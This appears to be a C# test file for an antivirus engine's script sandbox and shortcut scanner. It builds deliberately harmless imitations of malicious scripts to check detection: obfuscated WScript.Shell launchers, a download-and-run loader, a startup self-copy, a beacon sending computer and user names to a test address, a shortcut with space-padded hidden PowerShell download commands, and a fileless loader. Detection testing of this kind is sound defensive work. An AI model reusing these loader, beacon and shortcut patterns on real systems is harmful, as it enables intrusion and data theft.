using System.Diagnostics;
using System.Text;
using Rempart.Core.Engine;
using Rempart.Core.Engine.Scripts;
using Rempart.Core.Models;

namespace Rempart.Service.Cli;

/// <summary>
/// Bac à sable des scripts : imitations INOFFENSIVES (adresses réservées aux tests 192.0.2.x, faux programme de 512 octets
/// qui ne fait rien) exécutées sur le faux Windows du bac à sable, scripts sains, et limites (boucle sans fin, récursion,
/// mémoire). Les mots sensibles sont découpés (S) pour que ce programme ne contienne aucun motif d'attaque complet.
/// </summary>
internal static class ScriptEmulatorTests
{
    private static string S(params string[] parts) => string.Concat(parts);

    public static void Run(ScanEngine engine, ScanOptions options, Action<string, bool, string> truth)
    {
        string url = "http://192.0.2.10/";
        string shell = S("WScr", "ipt.Sh", "ell"), fso = S("Scripting.FileSys", "temObject"), http = S("MSXML2.XML", "HTTP");
        string stream = S("ADODB", ".Stream"), activeX = S("Active", "XObject"), dom = S("Microsoft.XML", "DOM");
        string run = S("R", "un"), save = S("SaveTo", "File"), startup = S("Start", "up");

        static byte[] Shortcut(string target, string arguments, string icon)
        {
            // En-tête MS-SHLLINK (76 octets), chemin relatif + arguments + icône en Unicode.
            using var ms = new MemoryStream();
            var w = new BinaryWriter(ms, Encoding.Unicode);
            w.Write(0x4C);
            w.Write(new Guid("00021401-0000-0000-C000-000000000046").ToByteArray());
            w.Write(0x8u | 0x20u | 0x40u | 0x80u);
            w.Write(new byte[0x4C - 0x18]);
            foreach (string part in new[] { target, arguments, icon })
            {
                w.Write((ushort)part.Length);
                w.Write(Encoding.Unicode.GetBytes(part));
            }

            w.Write(0);
            return ms.ToArray();
        }

        EmulationEvidence Ev(string js, string name = "facture.js", TimeSpan? budget = null) =>
            ScriptEmulator.Evidence(ScriptEmulator.Emulate(js, ".js", name, budget));

        ScriptOpinion Opinion(string js, EmulationEvidence ev) => ScriptBrain.Examine(js, ".js", ev);

        // 1. Tableau de chaînes mélangé + fonction de lecture (camouflage des bibliothèques d'obscurcissement).
        string words = string.Join(",", new[] { shell, run, "cmd /c echo rempart-test > %TEMP%\\t.txt", activeX }
            .Select(w => "'" + Convert.ToBase64String(Encoding.UTF8.GetBytes(w)) + "'"));
        string packed = "var _0x1=[" + words + "];function _0x2(i){return decodeURIComponent(escape(atob(_0x1[i])));}\n" +
                        "function atob(s){var c='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/',o='',b=0,n=0;" +
                        "for(var i=0;i<s.length;i++){var v=c.indexOf(s.charAt(i));if(v<0)continue;b=(b<<6)|v;n+=6;if(n>=8){n-=8;o+=String.fromCharCode((b>>n)&255);}}return o;}\n" +
                        "var _0x3=new this[_0x2(3)](_0x2(0));_0x3[_0x2(1)](_0x2(2),0,false);";
        var ev1 = Ev(packed);
        truth("Bac à sable : commande cachée dans un tableau de chaînes", ev1.Commands.Any(c => c.Contains("rempart-test", StringComparison.Ordinal)) &&
              ev1.Report.Completed, "la commande est vue en clair, exécutée nulle part");
        var op1 = Opinion(packed, ev1);
        truth($"Bac à sable : avis sur le tableau de chaînes ({op1.Finding?.Score})", op1.Finding is { Score: >= 80 } &&
              op1.Hidden.HasFlag(ScriptCapability.Launch), "lancement caché → chargeur caché");

        // 2. Télécharge, enregistre avec un flux binaire, puis lance le fichier enregistré.
        string loader = $"var x=new {activeX}('{http}');x.open('GET','{url}p.bin',false);x.send();\n" +
                        $"var s=new {activeX}('{stream}');s.Type=1;s.Open();s.Write(x.{S("response", "Body")});\n" +
                        $"var p=new {activeX}('{shell}').ExpandEnvironmentStrings('%TEMP%')+'\\\\p.exe';s.{save}(p,2);s.Close();\n" +
                        $"new {activeX}('{shell}').{run}(p,0);";
        var ev2 = Ev(loader);
        truth("Bac à sable : télécharge, enregistre, lance", ev2.Urls.Contains(url + "p.bin") &&
              ev2.Files.Any(f => f.Path.EndsWith(@"\AppData\Local\Temp\p.exe", StringComparison.OrdinalIgnoreCase)) &&
              ev2.Commands.Any(c => c.EndsWith(@"\p.exe", StringComparison.OrdinalIgnoreCase)), "adresse, fichier et commande notés");
        var op2 = Opinion(loader, ev2);
        truth($"Bac à sable : avis sur le téléchargeur ({op2.Finding?.Score})", op2.Finding is { Score: >= 70, Name: "Rempart:Script/Downloader" } &&
              op2.Finding.Description.Contains("bac à sable", StringComparison.Ordinal), "chaîne complète vue, expliquée");

        // 3. Compilation conditionnelle de JScript (code caché dans un commentaire que seul Windows exécute).
        string cc = $"/*@cc_on\n@if (@_jscript_version >= 5)\nvar w = new {activeX}('{shell}'); w.{run}('notepad.exe');\n@end\n@*/";
        var ev3 = Ev(cc);
        truth("Bac à sable : code caché en compilation conditionnelle", ev3.Commands.Contains("notepad.exe"), "@cc_on et @if lus comme Windows");
        truth("Bac à sable : annotations web laissées en commentaire", ScriptEmulator.Prepare("var a = /*@__PURE__*/ f();") == "var a = /*@__PURE__*/ f();",
              "sans @cc_on, rien ne change");

        // 4. Programme Windows décodé (Base64 via XMLDOM) puis déposé sur le disque.
        byte[] pe = new byte[512];
        pe[0] = (byte)'M';
        pe[1] = (byte)'Z';
        pe[0x3C] = 0x80;
        pe[0x80] = (byte)'P';
        pe[0x81] = (byte)'E';
        string dropper = $"var d=new {activeX}('{dom}').createElement('b');d.dataType='bin.base64';d.text='{Convert.ToBase64String(pe)}';\n" +
                         $"var s=new {activeX}('{stream}');s.Type=1;s.Open();s.Write(d.nodeTypedValue);s.{save}('C:\\\\Users\\\\Public\\\\m.exe',2);";
        var ev4 = Ev(dropper);
        truth("Bac à sable : programme décodé puis déposé", ev4.Programs.Count() == 1 && ev4.Programs.First().AsSpan().SequenceEqual(pe),
              "les octets exacts sont récupérés pour analyse");
        var op4 = Opinion(dropper, ev4);
        truth($"Bac à sable : avis sur le dépôt de programme ({op4.Finding?.Score})", op4.Finding is { Score: >= 85 }, "programme déposé → 85");

        // 5. Se recopie dans le dossier de démarrage.
        string install = $"var f=new {activeX}('{fso}');var sh=new {activeX}('{shell}');\n" +
                         $"f.CopyFile(WScript.{S("ScriptFull", "Name")}, sh.SpecialFolders('{startup}') + '\\\\upd.js', true);";
        var ev5 = Ev(install);
        truth("Bac à sable : se recopie au démarrage", ev5.CopiesSelf && ev5.Persistence.Count == 1, "copie de lui-même vers le démarrage");
        truth($"Bac à sable : avis sur l'auto-installation ({Opinion(install, ev5).Finding?.Score})",
              Opinion(install, ev5).Finding is { Score: >= 80 }, "recopie + démarrage → 80");

        // 6. Envoie le nom du PC à une adresse Internet, en boucle (porte dérobée qui attend ses ordres).
        string beacon = $"var n=new {activeX}('WScript.Network');while(true){{var x=new {activeX}('{http}');" +
                        $"x.open('POST','{url}is-ready',false);x.send(n.ComputerName+'|'+n.UserName);var r=x.responseText;" +
                        "if(r.length>0){eval(r);}WScript.Sleep(5000);}";
        var sw = Stopwatch.StartNew();
        var ev6 = Ev(beacon, budget: TimeSpan.FromSeconds(1));
        truth($"Bac à sable : boucle d'attente arrêtée ({sw.ElapsedMilliseconds} ms)", ev6.Report.TimedOut && sw.ElapsedMilliseconds < 5_000,
              "temps compté, aucune vraie attente");
        var op6 = Opinion(beacon, ev6);
        truth($"Bac à sable : avis sur la description du PC envoyée ({op6.Finding?.Score})", op6.Finding is { Name: "Rempart:Script/Backdoor", Score: >= 70 },
              "nom du faux PC retrouvé dans l'envoi");

        // 7. Ressemble à une bibliothèque web, mais se sert de Windows une fois exécuté.
        string disguised = "(function(window){'use strict';var document={};window.app={};var k=['Acti'+'veX'+'Object','WScr'+'ipt.Sh'+'ell'];" +
                           "var o=new window[k[0]](k[1]);o['R'+'un'](String.fromCharCode(99,109,100,32,47,99,32,101,99,104,111,32,114,101,109,112,97,114,116,45,116,101,115,116),0);})(this);";
        bool web = ScriptUnfolder.LooksLikeWebScript(disguised);
        var ev7 = Ev(disguised);
        var op7 = Opinion(disguised, ev7);
        truth($"Bac à sable : faux script web démasqué ({op7.Finding?.Score})", web && ev7.UsedWindows && op7.Finding is { Score: >= 70 },
              "classé web au premier regard, script Windows à l'exécution");

        // 8. Scripts sains.
        string admin = $"var sh=new {activeX}('{shell}');var t=sh.ExpandEnvironmentStrings('%TEMP%');WScript.Echo('Dossier temporaire : '+t);\n" +
                       "var d=new Date();WScript.Echo(d.getFullYear());";
        var ev8 = Ev(admin);
        truth("Bac à sable : petit script d'administration", ev8.Report.Completed && Opinion(admin, ev8).Finding is null, "aucun avis");
        string library = "(function(g){'use strict';function add(a,b){return a+b;}g.util={add:add,list:[1,2,3].map(function(x){return x*2;})};" +
                         "if(typeof document!=='undefined'){document.title='x';}})(this);";
        var ev9 = Ev(library);
        truth("Bac à sable : bibliothèque web", !ev9.UsedWindows && Opinion(library, ev9).Finding is null, "aucun objet de Windows, aucun avis");
        string quits = $"WScript.Quit(0);new {activeX}('{shell}').{run}('calc.exe');";
        var ev10 = Ev(quits);
        truth("Bac à sable : WScript.Quit arrête le script", ev10.Report.Completed && ev10.Commands.Count == 0, "rien après la sortie");

        // Code fabriqué par le constructeur des fonctions (ruse des obscurcisseurs), arguments de WScript vides.
        string ctor = $"if(WScript.Arguments.length!==0||WScript.Arguments.Count()!==0){{throw 1;}}" +
                      $"var f=(function(){{}}).constructor;f(\"var w=new {activeX}('{shell}');w.{run}('calc.exe');\")();";
        var ev11 = Ev(ctor);
        truth("Bac à sable : code fabriqué par le constructeur des fonctions", ev11.Commands.Contains("calc.exe") && ev11.Code.Count == 1,
              "code noté puis exécuté sur le faux Windows");

        // 9. Limites : récursion sans fin, imbrication extrême, mémoire.
        sw.Restart();
        var deep = ScriptEmulator.Emulate("function f(n){return f(n+1)+1;} f(0);", ".js", "r.js", TimeSpan.FromSeconds(1));
        var nested = ScriptEmulator.Emulate(new string('(', 5_000) + "1" + new string(')', 5_000) + ";", ".js", "n.js", TimeSpan.FromSeconds(1));
        var hog = ScriptEmulator.Emulate("var a=[];while(true){a.push(new Array(100000).join('x'));}", ".js", "m.js", TimeSpan.FromSeconds(2));
        truth($"Bac à sable : limites tenues ({sw.ElapsedMilliseconds} ms)", !deep.Completed && !hog.Completed && !nested.Crashed && !deep.Crashed &&
              sw.ElapsedMilliseconds < 15_000, "récursion, imbrication et mémoire arrêtées proprement");

        // 10. Raccourcis lus comme Windows : cible, arguments repoussés derrière des espaces, icône de document.
        var lo = new ScanOptions { MaliciousThreshold = options.MaliciousThreshold, SuspiciousThreshold = options.SuspiciousThreshold, UseCache = false };
        string ps = S(@"..\..\..\Windows\System32\WindowsPower", @"Shell\v1.0\power", "shell.exe");
        string lnkArgs = new string(' ', 280) + S("-w hid", "den -c \"iwr ", url, "a.exe -Out", "File $env:TEMP\\a.exe; st", "art $env:TEMP\\a.exe\"");
        byte[] trapped = Shortcut(ps, lnkArgs, @"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe,11");
        var link = ShortcutReader.Read(trapped);
        truth("Raccourcis : cible et arguments lus", link is { } l && l.Target!.EndsWith(S("power", "shell.exe"), StringComparison.OrdinalIgnoreCase) &&
              l.Arguments.TrimStart().StartsWith("-w", StringComparison.Ordinal), "comme Windows au double-clic");
        var lr = engine.ScanBuffer(trapped, "facture.pdf.lnk", lo);
        truth($"Raccourcis : raccourci piégé ({lr.Score})", lr.Verdict == Verdict.Malicious &&
              lr.Findings.Any(f => f.RuleId == "LNK.PADDING") && lr.Findings.Any(f => f.Description.StartsWith("Raccourci : ", StringComparison.Ordinal)),
              "commande cachée derrière des espaces, jugée comme au lancement");
        var calm = engine.ScanBuffer(Shortcut(@"C:\Program Files\Atelier\atelier.exe", "--profil travail", @"C:\Program Files\Atelier\atelier.exe,0"),
            "Atelier.lnk", lo);
        truth($"Raccourcis : raccourci ordinaire ({calm.Score})", calm.Verdict == Verdict.Clean, "aucun avis");

        // Cible rangée sur un autre ordinateur (bloc réseau du format) : serveur d'Internet ou partage de l'entreprise.
        static byte[] Remote(string share, string rest)
        {
            byte[] s = Encoding.Latin1.GetBytes(share + "\0"), r = Encoding.Latin1.GetBytes(rest + "\0");
            using var ms = new MemoryStream();
            var w = new BinaryWriter(ms);
            w.Write(0x4C);
            w.Write(new Guid("00021401-0000-0000-C000-000000000046").ToByteArray());
            w.Write(2u);
            w.Write(new byte[0x4C - 0x18]);
            foreach (int v in new[] { 0x1C + 0x14 + s.Length + r.Length, 0x1C, 2, 0, 0, 0x1C, 0x1C + 0x14 + s.Length, 0x14 + s.Length, 2, 0x14, 0, 0x20000 })
            {
                w.Write(v);
            }

            w.Write(s);
            w.Write(r);
            w.Write(0);
            return ms.ToArray();
        }

        var webDav = engine.ScanBuffer(Remote(@"\\essai.exemple.invalid@SSL\DavWWWRoot", @"facture\facture.exe"), "facture.lnk", lo);
        var office = engine.ScanBuffer(Remote(@"\\serveur01\commun", @"logiciels\compta.exe"), "Compta.lnk", lo);
        var nas = engine.ScanBuffer(Remote(@"\\nas.exemple.invalid@5006\DavWWWRoot", @"photos\noel.jpg"), "Photos.lnk", lo);
        truth($"Raccourcis : programme rangé sur un serveur d'Internet ({webDav.Score}, entreprise {office.Score})", webDav.Verdict == Verdict.Malicious && office.Verdict == Verdict.Clean && nas.Verdict == Verdict.Clean,
            "bloqué ; le partage d'une entreprise et les photos d'un serveur personnel sont permis");

        // 11. PowerShell en clair qui télécharge un programme .NET et le charge en mémoire, sans fichier.
        string fileless = S("$r = Invoke-Web", "Request ", url, "x.bin -UseBasicParsing\r\n[System.Reflection.Asse", "mbly]::Lo", "ad($r.Content).EntryPoint.Inv", "oke($null, $null)\r\n");
        var fr = engine.ScanBuffer(Encoding.UTF8.GetBytes(fileless), "outil.ps1", lo);
        truth($"Cerveau scripts : chargement en mémoire d'un programme téléchargé ({fr.Score})", fr.Verdict == Verdict.Malicious &&
              fr.Findings.Any(f => f.RuleId == ScriptBrain.RuleId && f.Name == "Rempart:Script/FilelessLoader"), "sans fichier sur le disque, même en clair");

        // 12. Programme isolé (service et outils) : même résultat qu'en mémoire, cache par contenu.
        if (ScriptEmulator.IsolatedRunner is not null)
        {
            string unique = packed + "\n// " + Guid.NewGuid().ToString("N");
            sw.Restart();
            var isolated = ScriptEmulator.TryEmulate(unique, ".js", "facture.js");
            long first = sw.ElapsedMilliseconds;
            sw.Restart();
            var again = ScriptEmulator.TryEmulate(unique, ".js", "facture.js");
            truth($"Bac à sable : programme isolé ({first} ms, puis {sw.ElapsedMilliseconds} ms)",
                  isolated is { } iso && iso.Commands.Any(c => c.Contains("rempart-test", StringComparison.Ordinal)) && ReferenceEquals(isolated, again),
                  "exécuté hors du service, une seule fois par contenu");

            // Chaîne complète : fichier analysé → bac à sable → cerveau → verdict.
            var o = new ScanOptions { MaliciousThreshold = options.MaliciousThreshold, SuspiciousThreshold = options.SuspiciousThreshold, UseCache = false };
            var r = engine.ScanBuffer(Encoding.UTF8.GetBytes(dropper + "\n// " + Guid.NewGuid().ToString("N")), "facture.js", o);
            truth($"Bac à sable : analyse d'un fichier ({r.Score})", r.Verdict == Verdict.Malicious &&
                  r.Findings.Any(f => f.RuleId == ScriptBrain.RuleId && f.Description.Contains("bac à sable", StringComparison.Ordinal)),
                  "verdict expliqué par ce que le script a fait");
        }
    }
}
